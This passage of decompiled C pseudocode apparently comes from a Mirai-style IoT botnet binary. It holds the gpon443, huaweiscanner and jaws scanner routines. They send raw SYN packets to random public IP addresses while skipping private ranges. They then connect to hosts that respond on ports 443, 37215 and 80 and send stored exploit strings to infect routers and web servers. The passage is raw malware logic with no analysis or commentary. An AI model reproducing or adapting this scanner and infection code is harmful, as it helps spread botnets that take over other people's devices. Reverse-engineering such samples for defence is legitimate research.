                   (uVar12 = (local_71a >> 0x18 | (local_71a & 0xff0000) >> 8 |
                              (local_71a & 0xff00) << 8 | local_71a << 0x18) - 1,
                   (uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                   uVar12 * 0x1000000) != local_72a))));
          if (0xff < iVar8) break;
          iVar23 = iVar8 * 0x2b68 + *DAT_000105cc;
          if (*(int *)(iVar23 + 8) != 0) {
            iVar18 = (iVar8 + 1) * 0x2b68 + *DAT_000105cc;
            do {
              iVar23 = iVar18;
              iVar8 = iVar8 + 1;
              if (iVar8 == 0x100) goto LAB_0000ffa4;
              iVar18 = iVar23 + 0x2b68;
            } while (*(int *)(iVar23 + 8) != 0);
          }
          if (iVar23 == 0) break;
          *(uint *)(iVar23 + 0xc) = local_72a;
          *(undefined2 *)(iVar23 + 0x10) = 0xbb01;
          gpon443_setup_connection();
        }
LAB_0000ffa4:
        local_cc.fds_bits[0] = 0;
        iVar8 = 4;
        do {
          iVar23 = iVar8 + 4;
          *(undefined4 *)((int)local_cc.fds_bits + iVar8) = 0;
          iVar8 = iVar23;
        } while (iVar23 != 0x80);
        local_14c.fds_bits[0] = 0;
        iVar8 = 4;
        do {
          iVar23 = iVar8 + 4;
          *(undefined4 *)((int)local_14c.fds_bits + iVar8) = 0;
          iVar8 = iVar23;
        } while (iVar23 != 0x80);
        uVar13 = 0;
        uVar12 = 0;
        local_2c[0] = 0;
        do {
          while( true ) {
            iVar19 = *DAT_000105cc;
            iVar8 = local_2c[0] * 0x2b68;
            iVar18 = iVar8 + iVar19;
            iVar23 = *(int *)(iVar18 + 8);
            if (iVar23 != 0) break;
LAB_00010048:
            local_2c[0] = local_2c[0] + 1;
            if (0xff < local_2c[0]) goto LAB_000100fc;
          }
          if ((uint)(*DAT_000105c8 - *(int *)(iVar18 + 4)) < 6) {
            if ((iVar23 == 3 || iVar23 == 1) || (iVar23 == 4)) {
              uVar22 = *(uint *)(iVar8 + iVar19);
              local_14c.fds_bits[uVar22 >> 5] =
                   local_14c.fds_bits[uVar22 >> 5] | 1 << (uVar22 & 0x1f);
              if ((int)uVar12 < (int)uVar22) {
                uVar12 = uVar22;
              }
            }
            else {
              uVar22 = *(uint *)(iVar8 + iVar19);
              if ((int)uVar13 < (int)uVar22) {
                uVar13 = uVar22;
              }
              local_cc.fds_bits[uVar22 >> 5] = local_cc.fds_bits[uVar22 >> 5] | 1 << (uVar22 & 0x1f)
              ;
            }
            goto LAB_00010048;
          }
          close(*(int *)(iVar8 + iVar19));
          *(undefined4 *)(iVar8 + iVar19) = 0xffffffff;
          *(undefined4 *)(iVar18 + 8) = 0;
          free(*(void **)(iVar18 + 0x450));
          *(undefined4 *)(iVar18 + 0x2b64) = 0;
          util_zero(iVar18 + 0x18,0x438);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
LAB_000100fc:
        local_3c.tv_sec = 3;
        if ((int)uVar12 < (int)uVar13) {
          uVar12 = uVar13;
        }
        local_3c.tv_usec = 0;
        select(uVar12 + 1,&local_cc,&local_14c,(fd_set *)0x0,&local_3c);
        tVar9 = time((time_t *)0x0);
        local_2c[0] = 0;
        *DAT_000105c8 = tVar9;
        do {
          iVar23 = *DAT_000105cc;
          iVar8 = local_2c[0] * 0x2b68;
          uVar12 = *(uint *)(iVar8 + iVar23);
          piVar20 = (int *)(iVar8 + iVar23);
          if (uVar12 != 0xffffffff) {
            iVar18 = (uVar12 >> 5) * 4;
            uVar13 = uVar12 & 0x1f;
            if ((local_14c.fds_bits[uVar12 >> 5] >> uVar13 & 1U) == 0) {
LAB_000101cc:
              if ((*(int *)((int)local_cc.fds_bits + iVar18) >> uVar13 & 1U) != 0) {
                while (piVar20[2] != 0) {
                  close(*piVar20);
                  if (piVar20[5] == 0x438) {
                    memmove(piVar20 + 6,piVar20 + 0x16,0x3f8);
                    piVar20[5] = piVar20[5] + -0x40;
                  }
                  piVar21 = piVar20 + 6;
                  *piVar14 = 0;
                  pvVar10 = (void *)((int)piVar21 + piVar20[5]);
                  sVar15 = recv(*piVar20,pvVar10,0x438 - piVar20[5],0x4000);
                  if (sVar15 < 1) {
                    if (sVar15 == 0) {
                      *piVar14 = 0x68;
                    }
                    else {
                      if (sVar15 != -1) goto LAB_00010264;
                      if (*piVar14 == 0xb) break;
                    }
                    if (piVar20[2] != 3) {
                      close(*piVar20);
                      *piVar20 = -1;
                      piVar20[2] = 0;
                      free((void *)piVar20[0x114]);
                      piVar20[0xad9] = 0;
                      util_zero(piVar21,0x438);
                      break;
                    }
                    close(*piVar20);
                    gpon443_setup_connection(piVar20);
                  }
                  else {
                    iVar8 = 0;
                    do {
                      if (*(char *)(iVar8 + (int)pvVar10) == '\0') {
                        *(undefined1 *)(iVar8 + (int)pvVar10) = 0x41;
                      }
                      iVar8 = iVar8 + 1;
                    } while (iVar8 != sVar15);
LAB_00010264:
                    tVar9 = *DAT_000105c8;
                    piVar20[5] = piVar20[5] + sVar15;
                    piVar20[1] = tVar9;
                    iVar8 = util_strlen(piVar21);
                    iVar23 = piVar20[2];
                    *(undefined1 *)((int)piVar20 + iVar8 + 0x18) = 0;
                    if (iVar23 == 2) {
                      pcVar16 = strtok((char *)piVar21,DAT_000105e4);
                      while (pcVar16 != (char *)0x0) {
                        sVar17 = strlen(pcVar16);
                        memmove(pcVar16,pcVar16 + 0xb,sVar17);
                        sVar17 = strlen(pcVar16);
                        uVar12 = 0;
                        if (sVar17 != 0) {
                          do {
                            cVar2 = pcVar16[uVar12];
                            if ((cVar2 == '\"' || cVar2 == ';') || (cVar2 == ' ')) {
                              pcVar16[uVar12] = '\0';
                            }
                            uVar12 = uVar12 + 1;
                            sVar17 = strlen(pcVar16);
                          } while (uVar12 < sVar17);
                        }
                        iVar18 = piVar20[0xad9];
                        iVar23 = piVar20[0x114];
                        pcVar16 = strdup(pcVar16);
                        iVar8 = piVar20[0xad9];
                        *(char **)(iVar23 + iVar18 * 4) = pcVar16;
                        piVar20[0xad9] = iVar8 + 1;
                        pcVar16 = strtok((char *)0x0,DAT_000105e4);
                      }
                    }
                    if ((*(int *)piVar20[0x114] == 0) && (((int *)piVar20[0x114])[1] == 0)) {
                      close(*piVar20);
                      *piVar20 = -1;
                      piVar20[2] = 0;
                      free((void *)piVar20[0x114]);
                      piVar20[0xad9] = 0;
                      util_zero(piVar21,0x438);
                    }
                    else {
                      close(*piVar20);
                      piVar20[0xad9] = 0;
                      *piVar20 = -1;
                      piVar20[2] = 3;
                      util_zero(piVar21,0x438);
                    }
                  }
                }
              }
            }
            else {
              local_34 = 4;
              local_30 = 0;
              iVar18 = getsockopt(uVar12,1,4,&local_30,&local_34);
              if (iVar18 == 0 && local_30 == 0) {
                if (piVar20[2] == 3) {
                  piVar21 = piVar20 + 0x115;
                  util_strcpy(piVar21,DAT_000105e8);
                  iVar18 = *(int *)(iVar8 + iVar23);
                  sVar17 = util_strlen(piVar21);
                  send(iVar18,piVar21,sVar17,0x4000);
                  util_zero(piVar21,5000);
                  util_zero(piVar20 + 6,0x438);
                  piVar20[2] = 0;
                  close(*(int *)(iVar8 + iVar23));
                  *(undefined4 *)(iVar8 + iVar23) = 0xffffffff;
                  goto LAB_00010158;
                }
                if (piVar20[2] != 4) {
                  pvVar10 = malloc(0x100);
                  uVar13 = *(uint *)(iVar8 + iVar23) & 0x1f;
                  iVar18 = (*(uint *)(iVar8 + iVar23) >> 5) << 2;
                  piVar20[0x114] = (int)pvVar10;
                  piVar20[2] = 3;
                  goto LAB_000101cc;
                }
              }
              else {
                close(*(int *)(iVar8 + iVar23));
                *(undefined4 *)(iVar8 + iVar23) = 0xffffffff;
              }
              piVar20[2] = 0;
            }
          }
LAB_00010158:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
      } while( true );
    }
    close(*DAT_000105d0);
  }
  exit(0);
}

// ---- huaweiscanner_scanner_kill @ 000105ec ----

void huaweiscanner_scanner_kill(void)

{
  kill(*DAT_00010610,9);
  return;
}

// ---- huaweiscanner_setup_connection @ 00010614 ----

void huaweiscanner_setup_connection(int *param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_20;
  
  local_20.sa_family = 0;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  if (*param_1 != -1) {
    close(*param_1);
  }
  iVar1 = socket(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    util_zero(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_20.sa_data._2_4_ = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    local_20.sa_data._0_2_ = *(ushort *)(param_1 + 4);
    local_20.sa_family = 2;
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    param_1[1] = *DAT_000106e4;
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    connect(*param_1,&local_20,0x10);
  }
  return;
}

// ---- huaweiscanner_scanner_init @ 000106e8 ----

void huaweiscanner_scanner_init(void)

{
  byte *pbVar1;
  byte bVar2;
  byte *pbVar3;
  byte *pbVar4;
  undefined2 uVar5;
  __pid_t _Var6;
  int iVar7;
  time_t tVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  int *piVar12;
  ssize_t sVar13;
  size_t __n;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int *piVar17;
  int iVar18;
  int *piVar19;
  int unaff_r9;
  int iVar20;
  bool bVar21;
  uint local_740;
  undefined1 auStack_736 [9];
  char local_72d;
  uint local_72a;
  int local_726;
  short local_722;
  ushort local_720;
  uint local_71a;
  byte local_715;
  fd_set local_14c;
  fd_set local_cc;
  sockaddr local_4c;
  timeval local_3c;
  socklen_t local_34;
  int local_30;
  int local_2c [2];
  
  local_2c[0] = 0;
  _Var6 = fork();
  *DAT_000111c0 = _Var6;
  if (0 < _Var6 || _Var6 == -1) {
    return;
  }
  iVar7 = util_local_addr();
  *DAT_000111c4 = iVar7;
  rand_init();
  tVar8 = time((time_t *)0x0);
  *DAT_000111c8 = tVar8;
  pvVar9 = calloc(0x100,0x518);
  *DAT_000111cc = (int)pvVar9;
  iVar7 = 0;
  do {
    iVar20 = *DAT_000111cc;
    local_2c[0] = iVar7 + 1;
    *(undefined4 *)(iVar20 + iVar7 * 0x518) = 0xffffffff;
    *(undefined4 *)(iVar7 * 0x518 + iVar20 + 8) = 0;
    iVar7 = local_2c[0];
  } while (local_2c[0] < 0x100);
  iVar7 = socket(2,3,6);
  *DAT_000111d0 = iVar7;
  if (iVar7 != -1) {
    uVar10 = fcntl(iVar7,3,0);
    fcntl(iVar7,4,uVar10 | 0x800);
    local_2c[0] = 1;
    iVar7 = setsockopt(*DAT_000111d0,0,3,local_2c,4);
    if (iVar7 == 0) {
      do {
        uVar10 = rand_next();
        pbVar3 = DAT_000111d4;
      } while (((uVar10 << 0x10) >> 0x18 | (uVar10 & 0xff) << 8) < 0x400);
      *DAT_000111d4 = *DAT_000111d4 & 0xf5 | 5;
      *pbVar3 = *pbVar3 & 0x4f | 0x40;
      pbVar3[2] = 0;
      pbVar3[3] = 0x28;
      uVar5 = rand_next();
      pbVar3 = DAT_000111d4;
      bVar2 = DAT_000111d4[0x20];
      DAT_000111d4[8] = 0x40;
      pbVar1 = DAT_000111d4;
      *(undefined2 *)(pbVar3 + 4) = uVar5;
      pbVar1[9] = 6;
      pbVar3[0x20] = bVar2 & 0x5f | 0x50;
      pbVar3[0x16] = 0x91;
      pbVar3[0x17] = 0x5f;
      *(short *)(pbVar1 + 0x14) = (short)uVar10;
      uVar5 = rand_next();
      pbVar3[0x21] = pbVar3[0x21] | 2;
      *(undefined2 *)(pbVar3 + 0x22) = uVar5;
      do {
        iVar7 = *DAT_000111c8;
        if (unaff_r9 != iVar7) {
          local_2c[0] = 0;
          do {
            local_4c.sa_data[10] = '\0';
            local_4c.sa_data[0xb] = '\0';
            local_4c.sa_data[0xc] = '\0';
            local_4c.sa_data[0xd] = '\0';
            local_4c.sa_family = 0;
            local_4c.sa_data[0] = '\0';
            local_4c.sa_data[1] = '\0';
            local_4c.sa_data[2] = '\0';
            local_4c.sa_data[3] = '\0';
            local_4c.sa_data[4] = '\0';
            local_4c.sa_data[5] = '\0';
            local_4c.sa_data[6] = '\0';
            local_4c.sa_data[7] = '\0';
            local_4c.sa_data[8] = '\0';
            local_4c.sa_data[9] = '\0';
            uVar5 = rand_next();
            pbVar1 = DAT_000111d4;
            iVar20 = *DAT_000111c4;
            *(undefined2 *)(DAT_000111d4 + 4) = uVar5;
            *(int *)(pbVar1 + 0xc) = iVar20;
            do {
              do {
                do {
                  do {
                    uVar11 = rand_next();
                    uVar15 = uVar11 & 0xff;
                    uVar16 = uVar11 >> 8 & 0xff;
                    uVar14 = uVar11 >> 0x18;
                  } while (uVar15 == 0 || uVar15 == 0x7f);
                } while (uVar15 == 3);
                bVar21 = 0x37 < uVar15;
                if (uVar15 != 0x38) {
                  bVar21 = uVar15 != 0xf;
                }
              } while ((((((!bVar21 || (uVar15 == 0x38 || uVar15 == 0x10)) || (uVar15 == 10)) ||
                         (uVar15 == 0xc0 && uVar16 == 0xa8)) ||
                        ((0xf < uVar16 && uVar15 == 0xac && (uVar16 < 0x20)))) ||
                       ((0x3f < uVar16 && uVar15 == 100 && (uVar16 < 0x7f)))) ||
                      ((uVar15 == 0xa9 && uVar16 == 0xff ||
                       (((0x11 < uVar16 && uVar15 == 0xc6 && (uVar16 < 0x14)) || (0xdf < uVar15)))))
                      );
              bVar21 = 10 < uVar15;
              if (uVar15 != 0xb) {
                bVar21 = uVar15 != 6;
              }
            } while ((((!bVar21 || (uVar15 == 0xb || uVar15 == 7)) ||
                      (uVar15 == 0x16 || uVar15 == 0x15)) || (uVar15 == 0x1c || uVar15 == 0x1a)) ||
                    (((uVar15 == 0x1e || uVar15 == 0x1d || (uVar15 == 0x37 || uVar15 == 0x21)) ||
                     (uVar15 == 0xd7 || uVar15 == 0xd6))));
            iVar20 = rand();
            pbVar1 = DAT_000111d4;
            iVar20 = iVar20 + ((int)((ulonglong)((longlong)DAT_000111d8 * (longlong)iVar20) >> 0x20)
                              - (iVar20 >> 0x1f)) * -3;
            if (iVar20 == 0) {
              uVar14 = uVar14 | 0x9c000000 | uVar16 << 0x10;
LAB_00010e78:
              local_740 = uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 |
                          (uVar11 >> 0x10 & 0xff) << 0x10 | uVar14 << 0x18;
            }
            else {
              if (iVar20 == 1) {
                uVar14 = uVar14 | 0xc5000000 | uVar16 << 0x10;
                goto LAB_00010e78;
              }
              if (iVar20 == 2) {
                uVar14 = uVar14 | 0x29000000 | uVar16 << 0x10;
                goto LAB_00010e78;
              }
              if (iVar20 == 3) {
                uVar14 = uVar16 << 0x10 | uVar15 << 0x18 | uVar14;
                goto LAB_00010e78;
              }
            }
            *(uint *)(DAT_000111d4 + 0x10) = local_740;
            pbVar1[10] = 0;
            pbVar1[0xb] = 0;
            uVar5 = checksum_generic(pbVar1,0x14);
            pbVar4 = DAT_000111d4;
            pbVar1 = DAT_000111d4 + 0x10;
            *(undefined2 *)(DAT_000111d4 + 10) = uVar5;
            *(undefined4 *)(pbVar3 + 0x18) = *(undefined4 *)pbVar1;
            pbVar3[0x16] = 0x91;
            pbVar3[0x17] = 0x5f;
            pbVar3[0x24] = 0;
            pbVar3[0x25] = 0;
            uVar5 = checksum_tcpudp(pbVar4,pbVar4 + 0x14,0x1400,0x14);
            pbVar1 = DAT_000111d4;
            local_4c.sa_data._2_4_ = *(undefined4 *)(DAT_000111d4 + 0x10);
            iVar20 = *DAT_000111d0;
            *(undefined2 *)(pbVar3 + 0x24) = uVar5;
            local_4c.sa_data._0_2_ = *(undefined2 *)(pbVar3 + 0x16);
            local_4c.sa_family = 2;
            sendto(iVar20,pbVar1,0x28,0x4000,&local_4c,0x10);
            local_2c[0] = local_2c[0] + 1;
            unaff_r9 = iVar7;
          } while (local_2c[0] < 0x140);
        }
        piVar12 = __GI___errno_location();
        iVar7 = 0;
        while( true ) {
          do {
            *piVar12 = 0;
            uVar14 = recvfrom(*DAT_000111d0,auStack_736,0x5ea,0x4000,(sockaddr *)0x0,
                              (socklen_t *)0x0);
            if (((int)uVar14 < 1) || (*piVar12 == 0xb)) goto LAB_00010d44;
          } while ((((uVar14 < 0x28) ||
                    (((local_726 != *DAT_000111c4 || (local_72d != '\x06')) || (local_722 != 0x5f91)
                     ))) || (((((uint)local_720 != (uVar10 & 0xffff) || ((local_715 & 2) == 0)) ||
                              ((local_715 & 0x10) == 0)) ||
                             (((local_715 & 4) != 0 || ((local_715 & 1) != 0)))))) ||
                  (uVar14 = (local_71a >> 0x18 | (local_71a & 0xff0000) >> 8 |
                             (local_71a & 0xff00) << 8 | local_71a << 0x18) - 1,
                  (uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 |
                  uVar14 * 0x1000000) != local_72a));
          if (0xff < iVar7) break;
          iVar20 = iVar7 * 0x518 + *DAT_000111cc;
          if (*(int *)(iVar20 + 8) != 0) {
            iVar18 = *DAT_000111cc + (iVar7 + 1) * 0x518;
            do {
              iVar20 = iVar18;
              iVar7 = iVar7 + 1;
              if (iVar7 == 0x100) goto LAB_00010d44;
              iVar18 = iVar20 + 0x518;
            } while (*(int *)(iVar20 + 8) != 0);
          }
          if (iVar20 == 0) break;
          *(uint *)(iVar20 + 0xc) = local_72a;
          *(undefined2 *)(iVar20 + 0x10) = 0x5f91;
          huaweiscanner_setup_connection();
        }
LAB_00010d44:
        local_cc.fds_bits[0] = 0;
        iVar7 = 4;
        do {
          iVar20 = iVar7 + 4;
          *(undefined4 *)((int)local_cc.fds_bits + iVar7) = 0;
          iVar7 = iVar20;
        } while (iVar20 != 0x80);
        local_14c.fds_bits[0] = 0;
        iVar7 = 4;
        do {
          iVar20 = iVar7 + 4;
          *(undefined4 *)((int)local_14c.fds_bits + iVar7) = 0;
          iVar7 = iVar20;
        } while (iVar20 != 0x80);
        uVar11 = 0;
        uVar14 = 0;
        local_2c[0] = 0;
        do {
          iVar18 = *DAT_000111cc;
          iVar7 = local_2c[0] * 0x518;
          iVar20 = iVar7 + iVar18;
          if (*(int *)(iVar20 + 8) != 0) {
            if ((uint)(*DAT_000111c8 - *(int *)(iVar20 + 4)) < 6) {
              if (*(int *)(iVar20 + 8) - 1U < 3) {
                uVar15 = *(uint *)(iVar7 + iVar18);
                local_14c.fds_bits[uVar15 >> 5] =
                     local_14c.fds_bits[uVar15 >> 5] | 1 << (uVar15 & 0x1f);
                if ((int)uVar14 < (int)uVar15) {
                  uVar14 = uVar15;
                }
              }
              else {
                uVar15 = *(uint *)(iVar7 + iVar18);
                if ((int)uVar11 < (int)uVar15) {
                  uVar11 = uVar15;
                }
                local_cc.fds_bits[uVar15 >> 5] =
                     local_cc.fds_bits[uVar15 >> 5] | 1 << (uVar15 & 0x1f);
              }
            }
            else {
              close(*(int *)(iVar7 + iVar18));
              *(undefined4 *)(iVar7 + iVar18) = 0xffffffff;
              *(undefined4 *)(iVar20 + 8) = 0;
              util_zero(iVar20 + 0x18,0x100);
            }
          }
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
        local_3c.tv_sec = 1;
        if ((int)uVar14 < (int)uVar11) {
          uVar14 = uVar11;
        }
        local_3c.tv_usec = 0;
        select(uVar14 + 1,&local_cc,&local_14c,(fd_set *)0x0,&local_3c);
        tVar8 = time((time_t *)0x0);
        local_2c[0] = 0;
        *DAT_000111c8 = tVar8;
        do {
          iVar20 = *DAT_000111cc;
          iVar7 = local_2c[0] * 0x518;
          uVar14 = *(uint *)(iVar7 + iVar20);
          piVar19 = (int *)(iVar7 + iVar20);
          if (uVar14 != 0xffffffff) {
            iVar18 = (uVar14 >> 5) * 4;
            uVar11 = uVar14 & 0x1f;
            if ((local_14c.fds_bits[uVar14 >> 5] >> uVar11 & 1U) == 0) {
LAB_00010f30:
              if ((*(int *)((int)local_cc.fds_bits + iVar18) >> uVar11 & 1U) != 0) {
                while (piVar19[2] != 0) {
                  if (piVar19[5] == 0x100) {
                    memmove(piVar19 + 6,piVar19 + 0x16,0xc0);
                    piVar19[5] = piVar19[5] + -0x40;
                  }
                  piVar17 = piVar19 + 6;
                  *piVar12 = 0;
                  pvVar9 = (void *)((int)piVar17 + piVar19[5]);
                  sVar13 = recv(*piVar19,pvVar9,0x100 - piVar19[5],0x4000);
                  if (sVar13 < 1) {
                    if (sVar13 == 0) {
                      *piVar12 = 0x68;
                    }
                    else {
                      if (sVar13 != -1) goto LAB_000110c8;
                      if (*piVar12 == 0xb) break;
                    }
                    if (piVar19[2] != 2) {
                      close(*piVar19);
                      piVar19[2] = 0;
                      *piVar19 = -1;
                      util_zero(piVar17,0x100);
                      break;
                    }
                    close(*piVar19);
                    huaweiscanner_setup_connection(piVar19);
                  }
                  else {
                    iVar7 = 0;
                    do {
                      if (*(char *)(iVar7 + (int)pvVar9) == '\0') {
                        *(undefined1 *)(iVar7 + (int)pvVar9) = 0x41;
                      }
                      iVar7 = iVar7 + 1;
                    } while (iVar7 != sVar13);
LAB_000110c8:
                    tVar8 = *DAT_000111c8;
                    piVar19[5] = piVar19[5] + sVar13;
                    piVar19[1] = tVar8;
                    iVar7 = util_strlen(piVar17);
                    *(undefined1 *)((int)piVar19 + iVar7 + 0x18) = 0;
                  }
                }
              }
            }
            else {
              local_34 = 4;
              local_30 = 0;
              iVar18 = getsockopt(uVar14,1,4,&local_30,&local_34);
              if (iVar18 == 0 && local_30 == 0) {
                if (piVar19[2] == 2) {
                  piVar17 = piVar19 + 0x46;
                  util_strcpy(piVar17,DAT_000111dc);
                  iVar18 = *(int *)(iVar7 + iVar20);
                  __n = util_strlen(piVar17);
                  send(iVar18,piVar17,__n,0x4000);
                  util_zero(piVar17,0x400);
                  util_zero(piVar19 + 6,0x100);
                  close(*(int *)(iVar7 + iVar20));
                  huaweiscanner_setup_connection(piVar19);
                  piVar19[2] = 3;
                  goto LAB_00010f4c;
                }
                if (piVar19[2] != 3) {
                  uVar11 = *(uint *)(iVar7 + iVar20) & 0x1f;
                  iVar18 = (*(uint *)(iVar7 + iVar20) >> 5) << 2;
                  piVar19[2] = 2;
                  goto LAB_00010f30;
                }
              }
              close(*(int *)(iVar7 + iVar20));
              *(undefined4 *)(iVar7 + iVar20) = 0xffffffff;
              piVar19[2] = 0;
            }
          }
LAB_00010f4c:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
      } while( true );
    }
    close(*DAT_000111d0);
  }
  exit(0);
}

// ---- jaws_kill @ 000111e0 ----

void jaws_kill(void)

{
  kill(*DAT_00011204,9);
  return;
}

// ---- jaws_setup_connection @ 00011208 ----

void jaws_setup_connection(int *param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_20;
  
  local_20.sa_family = 0;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  if (*param_1 != -1) {
    close(*param_1);
  }
  iVar1 = socket(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    util_zero(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_20.sa_data._2_4_ = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    local_20.sa_data._0_2_ = *(ushort *)(param_1 + 4);
    local_20.sa_family = 2;
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    param_1[1] = *DAT_000112d8;
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    connect(*param_1,&local_20,0x10);
  }
  return;
}

// ---- jaws_scanner @ 000112dc ----

void jaws_scanner(void)

{
  byte bVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined2 uVar4;
  __pid_t _Var5;
  int iVar6;
  time_t tVar7;
  void *pvVar8;
  uint uVar9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  size_t __n;
  uint uVar13;
  int *piVar14;
  int iVar15;
  int *piVar16;
  int unaff_r9;
  int iVar17;
  uint uVar18;
  bool bVar19;
  undefined1 auStack_736 [9];
  char local_72d;
  uint local_72a;
  int local_726;
  short local_722;
  ushort local_720;
  uint local_71a;
  byte local_715;
  fd_set local_14c;
  fd_set local_cc;
  sockaddr local_4c;
  timeval local_3c;
  socklen_t local_34;
  int local_30;
  int local_2c [2];
  
  local_2c[0] = 0;
  _Var5 = fork();
  *DAT_00011d38 = _Var5;
  if (0 < _Var5 || _Var5 == -1) {
    return;
  }
  iVar6 = util_local_addr();
  *DAT_00011d3c = iVar6;
  rand_init();
  tVar7 = time((time_t *)0x0);
  *DAT_00011d40 = tVar7;
  pvVar8 = calloc(0x100,0x518);
  *DAT_00011d44 = (int)pvVar8;
  iVar6 = 0;
  do {
    iVar17 = *DAT_00011d44;
    local_2c[0] = iVar6 + 1;
    *(undefined4 *)(iVar17 + iVar6 * 0x518) = 0xffffffff;
    *(undefined4 *)(iVar6 * 0x518 + iVar17 + 8) = 0;
    iVar6 = local_2c[0];
  } while (local_2c[0] < 0x100);
  iVar6 = socket(2,3,6);
  *DAT_00011d48 = iVar6;
  if (iVar6 != -1) {
    uVar9 = fcntl(iVar6,3,0);
    fcntl(iVar6,4,uVar9 | 0x800);
    local_2c[0] = 1;
    iVar6 = setsockopt(*DAT_00011d48,0,3,local_2c,4);
    if (iVar6 == 0) {
      do {
        uVar9 = rand_next();
        pbVar2 = DAT_00011d4c;
      } while (((uVar9 & 0xff) << 8 | (uVar9 << 0x10) >> 0x18) < 0x400);
      *DAT_00011d4c = *DAT_00011d4c & 0xf5 | 5;
      *pbVar2 = *pbVar2 & 0x4f | 0x40;
      pbVar2[2] = 0;
      pbVar2[3] = 0x28;
      uVar4 = rand_next();
      pbVar2 = DAT_00011d4c;
      bVar1 = DAT_00011d4c[0x20];
      DAT_00011d4c[8] = 0x40;
      pbVar3 = DAT_00011d4c;
      *(undefined2 *)(pbVar2 + 4) = uVar4;
      pbVar3[9] = 6;
      pbVar2[0x20] = bVar1 & 0x5f | 0x50;
      *(short *)(pbVar3 + 0x14) = (short)uVar9;
      pbVar2[0x16] = 0;
      pbVar2[0x17] = 0x50;
      uVar4 = rand_next();
      pbVar2[0x21] = pbVar2[0x21] | 2;
      *(undefined2 *)(pbVar2 + 0x22) = uVar4;
      do {
        iVar6 = *DAT_00011d40;
        if (unaff_r9 != iVar6) {
          local_2c[0] = 0;
          do {
            local_4c.sa_data[10] = '\0';
            local_4c.sa_data[0xb] = '\0';
            local_4c.sa_data[0xc] = '\0';
            local_4c.sa_data[0xd] = '\0';
            local_4c.sa_family = 0;
            local_4c.sa_data[0] = '\0';
            local_4c.sa_data[1] = '\0';
            local_4c.sa_data[2] = '\0';
            local_4c.sa_data[3] = '\0';
            local_4c.sa_data[4] = '\0';
            local_4c.sa_data[5] = '\0';
            local_4c.sa_data[6] = '\0';
            local_4c.sa_data[7] = '\0';
            local_4c.sa_data[8] = '\0';
            local_4c.sa_data[9] = '\0';
            uVar4 = rand_next();
            pbVar3 = DAT_00011d4c;
            iVar17 = *DAT_00011d3c;
            *(undefined2 *)(DAT_00011d4c + 4) = uVar4;
            *(int *)(pbVar3 + 0xc) = iVar17;
            do {
              do {
                do {
                  do {
                    uVar10 = rand_next();
                    pbVar3 = DAT_00011d4c;
                    uVar13 = uVar10 & 0xff;
                    uVar18 = uVar10 >> 8 & 0xff;
                  } while (uVar13 == 0 || uVar13 == 0x7f);
                } while (uVar13 == 3);
                bVar19 = 0x37 < uVar13;
                if (uVar13 != 0x38) {
                  bVar19 = uVar13 != 0xf;
                }
              } while ((((((!bVar19 || (uVar13 == 0x38 || uVar13 == 0x10)) || (uVar13 == 10)) ||
                         (uVar13 == 0xc0 && uVar18 == 0xa8)) ||
                        ((0xf < uVar18 && uVar13 == 0xac && (uVar18 < 0x20)))) ||
                       ((0x3f < uVar18 && uVar13 == 100 && (uVar18 < 0x7f)))) ||
                      ((uVar13 == 0xa9 && uVar18 == 0xff ||
                       (((0x11 < uVar18 && uVar13 == 0xc6 && (uVar18 < 0x14)) || (0xdf < uVar13)))))
                      );
              bVar19 = 10 < uVar13;
              if (uVar13 != 0xb) {
                bVar19 = uVar13 != 6;
              }
            } while ((((!bVar19 || (uVar13 == 0xb || uVar13 == 7)) ||
                      (uVar13 == 0x16 || uVar13 == 0x15)) || (uVar13 == 0x1c || uVar13 == 0x1a)) ||
                    (((uVar13 == 0x1e || uVar13 == 0x1d || (uVar13 == 0x37 || uVar13 == 0x21)) ||
                     (uVar13 == 0xd7 || uVar13 == 0xd6))));
            *(uint *)(DAT_00011d4c + 0x10) =
